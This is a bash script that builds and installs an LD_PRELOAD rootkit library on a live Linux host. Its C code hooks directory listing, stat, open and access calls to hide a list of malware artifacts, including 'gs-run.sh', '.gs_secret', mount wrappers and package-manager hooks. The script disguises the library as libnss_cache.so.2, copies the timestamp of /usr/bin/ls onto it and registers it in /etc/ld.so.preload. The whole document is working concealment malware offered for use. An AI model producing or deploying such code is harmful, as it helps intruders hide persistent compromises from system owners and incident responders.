#!/bin/bash
# fix_hide.sh — recompile LD_PRELOAD hide-list on LIVE host (no full reinstall)
# v7-hide-complete: full artifact hide (cache+units+cron+hooks+mount.real/orig+lib)
# Usage (root): bash fix_hide.sh

set -u
export LD_PRELOAD=
unset LD_PRELOAD
export PATH=/usr/local/sbin:/usr/local/bin:/usr/sbin:/usr/bin:/sbin:/bin

RED='\033[0;31m'; GREEN='\033[0;32m'; YELLOW='\033[1;33m'; NC='\033[0m'
say(){ echo -e "${GREEN}[+]${NC} $*"; }
warn(){ echo -e "${YELLOW}[!]${NC} $*"; }
err(){ echo -e "${RED}[-]${NC} $*"; }

if [ "$(id -u)" -ne 0 ]; then err "Must be root"; exit 1; fi

LIBDIR=""
for d in /usr/lib64 /usr/lib/x86_64-linux-gnu /usr/lib; do
    if [ -f "$d/libnss_files.so.2" ] || [ -d "$d" ]; then
        [ -z "$LIBDIR" ] && LIBDIR="$d"
        [ -f "$d/libnss_cache.so.2" ] && LIBDIR="$d" && break
    fi
done
[ -z "$LIBDIR" ] && LIBDIR=/usr/lib64
HIDE_LIB="${HIDE_LIB:-$LIBDIR/libnss_cache.so.2}"
PRELOAD="${PRELOAD:-/etc/ld.so.preload}"

if ! command -v gcc >/dev/null 2>&1; then
    warn "gcc missing — trying install..."
    if command -v dnf >/dev/null 2>&1; then dnf install -y gcc glibc-devel 2>/dev/null
    elif command -v yum >/dev/null 2>&1; then yum install -y gcc glibc-devel 2>/dev/null
    elif command -v apt-get >/dev/null 2>&1; then apt-get install -y -qq gcc libc6-dev 2>/dev/null
    fi
fi
command -v gcc >/dev/null 2>&1 || { err "gcc required"; exit 1; }

SRC=/tmp/.libhide_fix_$$.c
cat > "$SRC" << 'CPPEOF'
#define _GNU_SOURCE
#include <stdio.h>
#include <stdlib.h>
#include <string.h>
#include <dlfcn.h>
#include <dirent.h>
#include <sys/types.h>
#include <sys/stat.h>
#include <fcntl.h>
#include <unistd.h>
#include <stdarg.h>
#include <errno.h>
#include <linux/stat.h>
#include <sys/syscall.h>

/* basenames / substrings — readdir only sees d_name */
static const char *hide_list[] = {
    "systemd-reset", ".systemd-reset", "mount-cache",
    "mount.real", "mount.orig", ".systemd-cache", "mount-sync",
    "gs-run.sh", "gs-status.sh", "sysconf.dat",
    ".gs_secret", ".gs.lock", ".gs.pid",
    ".xk", "apt-hook.sh", "libnss_cache",
    "99-cache", "mount-restore", "zz-mount-restore",
    NULL
};

#define MAX_TRACK 128
static struct { DIR *d; char path[512]; } track[MAX_TRACK];
static int ntrack = 0;

static void track_add(DIR *d, const char *path) {
    int i;
    if (!d || !path) return;
    for (i = 0; i < ntrack; i++) {
        if (track[i].d == d) {
            strncpy(track[i].path, path, sizeof(track[i].path) - 1);
            track[i].path[sizeof(track[i].path) - 1] = 0;
            return;
        }
    }
    if (ntrack >= MAX_TRACK) return;
    track[ntrack].d = d;
    strncpy(track[ntrack].path, path, sizeof(track[ntrack].path) - 1);
    track[ntrack].path[sizeof(track[ntrack].path) - 1] = 0;
    ntrack++;
}

static const char *track_get(DIR *d) {
    int i;
    for (i = 0; i < ntrack; i++)
        if (track[i].d == d) return track[i].path;
    return NULL;
}

static void track_del(DIR *d) {
    int i;
    for (i = 0; i < ntrack; i++) {
        if (track[i].d == d) {
            track[i] = track[ntrack - 1];
            ntrack--;
            return;
        }
    }
}

static int ends_with(const char *s, const char *suf) {
    size_t ls, lf;
    if (!s || !suf) return 0;
    ls = strlen(s); lf = strlen(suf);
    if (lf > ls) return 0;
    return strcmp(s + ls - lf, suf) == 0;
}

static int should_hide_entry(const char *parent, const char *name) {
    int i;
    if (!name || name[0] == 0) return 0;
    if (strcmp(name, ".") == 0 || strcmp(name, "..") == 0) return 0;
    if (parent && (ends_with(parent, "/systemd") || ends_with(parent, "/systemd/"))
        && strcmp(name, ".cache") == 0)
        return 1;
    for (i = 0; hide_list[i] != NULL; i++)
        if (strstr(name, hide_list[i])) return 1;
    return 0;
}

static int should_hide(const char *name) {
    return should_hide_entry(NULL, name);
}

static int hide_stat(const char *path) {
    int i;
    if (!path) return 0;
    if (strstr(path, "/systemd/.cache") != NULL) return 1;
    if (strstr(path, "/systemd/systemd-reset") != NULL) return 1;
    if (strstr(path, "/apt/apt.conf.d/99-cache") != NULL) return 1;
    if (strstr(path, "/yum/post-actions/mount-restore") != NULL) return 1;
    if (strstr(path, "/dnf/plugins/post-transaction-actions.d/mount-restore") != NULL) return 1;
    if (strstr(path, "/pacman.d/hooks/zz-mount-restore") != NULL) return 1;
    if (strstr(path, "/zypp/post-install.d/zz-mount-restore") != NULL) return 1;
    if (strstr(path, "/usr/bin/mount.real") != NULL) return 1;
    if (strstr(path, "/usr/bin/mount.orig") != NULL) return 1;
    for (i = 0; hide_list[i] != NULL; i++)
        if (strstr(path, hide_list[i])) return 1;
    return 0;
}

static DIR *(*orig_opendir)(const char *) = NULL;
static int (*orig_closedir)(DIR *) = NULL;
static struct dirent64 *(*orig_readdir64)(DIR *) = NULL;
static struct dirent   *(*orig_readdir)(DIR *)   = NULL;

DIR *opendir(const char *name) {
    DIR *d;
    if (hide_stat(name)) { errno = ENOENT; return NULL; }
    if (!orig_opendir) orig_opendir = dlsym(RTLD_NEXT, "opendir");
    d = orig_opendir(name);
    if (d && name) track_add(d, name);
    return d;
}

int closedir(DIR *dirp) {
    if (!orig_closedir) orig_closedir = dlsym(RTLD_NEXT, "closedir");
    track_del(dirp);
    return orig_closedir(dirp);
}

struct dirent64 *readdir64(DIR *dirp) {
    const char *parent;
    struct dirent64 *ent;
    if (!orig_readdir64) orig_readdir64 = dlsym(RTLD_NEXT, "readdir64");
    parent = track_get(dirp);
    while ((ent = orig_readdir64(dirp)) != NULL)
        if (!should_hide_entry(parent, ent->d_name)) return ent;
    return NULL;
}

struct dirent *readdir(DIR *dirp) {
    const char *parent;
    struct dirent *ent;
    if (!orig_readdir) orig_readdir = dlsym(RTLD_NEXT, "readdir");
    parent = track_get(dirp);
    while ((ent = orig_readdir(dirp)) != NULL)
        if (!should_hide_entry(parent, ent->d_name)) return ent;
    return NULL;
}

int stat(const char *path, struct stat *buf) {
    static int (*orig)(const char *, struct stat *) = NULL;
    if (!orig) orig = dlsym(RTLD_NEXT, "stat");
    if (hide_stat(path)) { errno = ENOENT; return -1; }
    return orig(path, buf);
}

int lstat(const char *path, struct stat *buf) {
    static int (*orig)(const char *, struct stat *) = NULL;
    if (!orig) orig = dlsym(RTLD_NEXT, "lstat");
    if (hide_stat(path)) { errno = ENOENT; return -1; }
    return orig(path, buf);
}

int __xstat(int ver, const char *path, struct stat *buf) {
    static int (*orig)(int, const char *, struct stat *) = NULL;
    if (!orig) orig = dlsym(RTLD_NEXT, "__xstat");
    if (!orig) return stat(path, buf);
    if (hide_stat(path)) { errno = ENOENT; return -1; }
    return orig(ver, path, buf);
}

int __lxstat(int ver, const char *path, struct stat *buf) {
    static int (*orig)(int, const char *, struct stat *) = NULL;
    if (!orig) orig = dlsym(RTLD_NEXT, "__lxstat");
    if (!orig) return lstat(path, buf);
    if (hide_stat(path)) { errno = ENOENT; return -1; }
    return orig(ver, path, buf);
}

int __xstat64(int ver, const char *path, struct stat64 *buf) {
    static int (*orig)(int, const char *, struct stat64 *) = NULL;
    if (!orig) orig = dlsym(RTLD_NEXT, "__xstat64");
    if (!orig) { errno = ENOSYS; return -1; }
    if (hide_stat(path)) { errno = ENOENT; return -1; }
    return orig(ver, path, buf);
}

int __lxstat64(int ver, const char *path, struct stat64 *buf) {
    static int (*orig)(int, const char *, struct stat64 *) = NULL;
    if (!orig) orig = dlsym(RTLD_NEXT, "__lxstat64");
    if (!orig) { errno = ENOSYS; return -1; }
    if (hide_stat(path)) { errno = ENOENT; return -1; }
    return orig(ver, path, buf);
}

int fstatat(int dirfd, const char *path, struct stat *buf, int flags) {
    static int (*orig)(int, const char *, struct stat *, int) = NULL;
    if (!orig) orig = dlsym(RTLD_NEXT, "fstatat");
    if (path && path[0] == '/' && hide_stat(path)) { errno = ENOENT; return -1; }
    if (path && path[0] != '/' && should_hide(path)) { errno = ENOENT; return -1; }
    if (!orig) { errno = ENOSYS; return -1; }
    return orig(dirfd, path, buf, flags);
}

int fstatat64(int dirfd, const char *path, struct stat64 *buf, int flags) {
    static int (*orig)(int, const char *, struct stat64 *, int) = NULL;
    if (!orig) orig = dlsym(RTLD_NEXT, "fstatat64");
    if (path && path[0] == '/' && hide_stat(path)) { errno = ENOENT; return -1; }
    if (path && path[0] != '/' && should_hide(path)) { errno = ENOENT; return -1; }
    if (!orig) { errno = ENOSYS; return -1; }
    return orig(dirfd, path, buf, flags);
}

int newfstatat(int dirfd, const char *path, struct stat *buf, int flags) {
    return fstatat(dirfd, path, buf, flags);
}

/* coreutils stat/ls often use statx(2) */
int statx(int dirfd, const char *path, int flags, unsigned int mask, struct statx *buf) {
    static int (*orig)(int, const char *, int, unsigned int, struct statx *) = NULL;
    if (!orig) orig = dlsym(RTLD_NEXT, "statx");
    if (path && path[0] == '/' && hide_stat(path)) { errno = ENOENT; return -1; }
    if (path && path[0] != '/' && should_hide(path)) { errno = ENOENT; return -1; }
    if (!orig) {
#ifdef SYS_statx
        return syscall(SYS_statx, dirfd, path, flags, mask, buf);
#else
        errno = ENOSYS; return -1;
#endif
    }
    return orig(dirfd, path, flags, mask, buf);
}

int open(const char *path, int flags, ...) {
    static int (*orig)(const char *, int, mode_t) = NULL;
    mode_t mode = 0;
    if (!orig) orig = dlsym(RTLD_NEXT, "open");
    if (hide_stat(path)) { errno = ENOENT; return -1; }
    if (flags & O_CREAT) {
        va_list ap; va_start(ap, flags);
        mode = va_arg(ap, mode_t); va_end(ap);
        return orig(path, flags, mode);
    }
    return orig(path, flags, 0);
}

int open64(const char *path, int flags, ...) {
    static int (*orig)(const char *, int, mode_t) = NULL;
    mode_t mode = 0;
    if (!orig) orig = dlsym(RTLD_NEXT, "open64");
    if (hide_stat(path)) { errno = ENOENT; return -1; }
    if (flags & O_CREAT) {
        va_list ap; va_start(ap, flags);
        mode = va_arg(ap, mode_t); va_end(ap);
        if (orig) return orig(path, flags, mode);
        return open(path, flags, mode);
    }
    if (orig) return orig(path, flags, 0);
    return open(path, flags);
}

int openat(int dirfd, const char *path, int flags, ...) {
    static int (*orig)(int, const char *, int, mode_t) = NULL;
    mode_t mode = 0;
    if (!orig) orig = dlsym(RTLD_NEXT, "openat");
    if (path && path[0] == '/' && hide_stat(path)) { errno = ENOENT; return -1; }
    if (path && path[0] != '/' && should_hide(path)) { errno = ENOENT; return -1; }
    if (flags & O_CREAT) {
        va_list ap; va_start(ap, flags);
        mode = va_arg(ap, mode_t); va_end(ap);
        return orig(dirfd, path, flags, mode);
    }
    return orig(dirfd, path, flags, 0);
}

FILE *fopen(const char *path, const char *mode) {
    static FILE *(*orig)(const char *, const char *) = NULL;
    if (!orig) orig = dlsym(RTLD_NEXT, "fopen");
    if (hide_stat(path)) { errno = ENOENT; return NULL; }
    return orig(path, mode);
}

int access(const char *path, int mode) {
    static int (*orig)(const char *, int) = NULL;
    if (!orig) orig = dlsym(RTLD_NEXT, "access");
    if (hide_stat(path)) { errno = ENOENT; return -1; }
    return orig(path, mode);
}

int faccessat(int dirfd, const char *path, int mode, int flags) {
    static int (*orig)(int, const char *, int, int) = NULL;
    if (!orig) orig = dlsym(RTLD_NEXT, "faccessat");
    if (path && path[0] == '/' && hide_stat(path)) { errno = ENOENT; return -1; }
    if (path && path[0] != '/' && should_hide(path)) { errno = ENOENT; return -1; }
    if (!orig) { errno = ENOSYS; return -1; }
    return orig(dirfd, path, mode, flags);
}

CPPEOF

OUT=/tmp/.libnss_new_$$.so
say "Compiling hide lib -> $OUT"
if ! gcc -shared -fPIC -O2 -o "$OUT" "$SRC" -ldl 2>/tmp/.libhide_err; then
    err "compile failed:"
    cat /tmp/.libhide_err 2>/dev/null
    rm -f "$SRC" "$OUT"
    exit 1
fi

say "Installing $HIDE_LIB"
cp -f "$OUT" "$HIDE_LIB"
chmod 644 "$HIDE_LIB"
chown root:root "$HIDE_LIB" 2>/dev/null || true
touch -r /usr/bin/ls "$HIDE_LIB" 2>/dev/null || true

if [ -f "$PRELOAD" ]; then
    if ! grep -qF "$HIDE_LIB" "$PRELOAD" 2>/dev/null; then
        echo "$HIDE_LIB" >> "$PRELOAD"
        say "Appended to $PRELOAD"
    else
        say "Already in $PRELOAD"
    fi
else
    echo "$HIDE_LIB" > "$PRELOAD"
    chmod 644 "$PRELOAD"
    say "Created $PRELOAD"
fi

rm -f "$SRC" "$OUT" /tmp/.libhide_err

say "Done. Test in a NEW shell (preload loads at process start):"
echo "  bash -c 'ls -la /usr/lib/systemd/.cache/'     # expect: No such file or directory"
echo "  bash -c 'ls -la /usr/lib/systemd/ | grep -E \"cache|reset\" || echo hidden_ok'"
echo "  bash -c 'stat /usr/lib/systemd/.cache/gs-run.sh'  # expect ENOENT"
echo "  LD_PRELOAD= ls -la /usr/lib/systemd/.cache/   # bypass — files still on disk"
echo ""

export LD_PRELOAD="$HIDE_LIB"
if [ -d /usr/lib/systemd/.cache ] || [ -e /usr/lib/systemd/.cache ]; then
    if ls /usr/lib/systemd/.cache >/dev/null 2>&1; then
        N=$(ls -1 /usr/lib/systemd/.cache/ 2>/dev/null | wc -l | tr -d ' ')
        warn "Path still listable, entries=$N"
        ls -la /usr/lib/systemd/.cache/ 2>&1 | head -15
    else
        say "HIDE WORKS (path returns ENOENT)"
    fi
    if ls -la /usr/lib/systemd/ 2>/dev/null | grep -qE '\.cache|systemd-reset|mount-cache|mount\.real'; then
        warn "Parent listing still shows sensitive names"
        ls -la /usr/lib/systemd/ 2>/dev/null | grep -E 'cache|reset|mount' || true
    else
        say "Parent /usr/lib/systemd listing clean"
    fi
else
    # may already be hidden via old process preload
    if LD_PRELOAD= test -d /usr/lib/systemd/.cache; then
        if ls /usr/lib/systemd/.cache >/dev/null 2>&1; then
            warn "dir exists on disk but preload may not hide it"
        else
            say "HIDE WORKS"
        fi
    else
        say "No live .cache (or already hidden) — compile/install OK"
    fi
fi
unset LD_PRELOAD
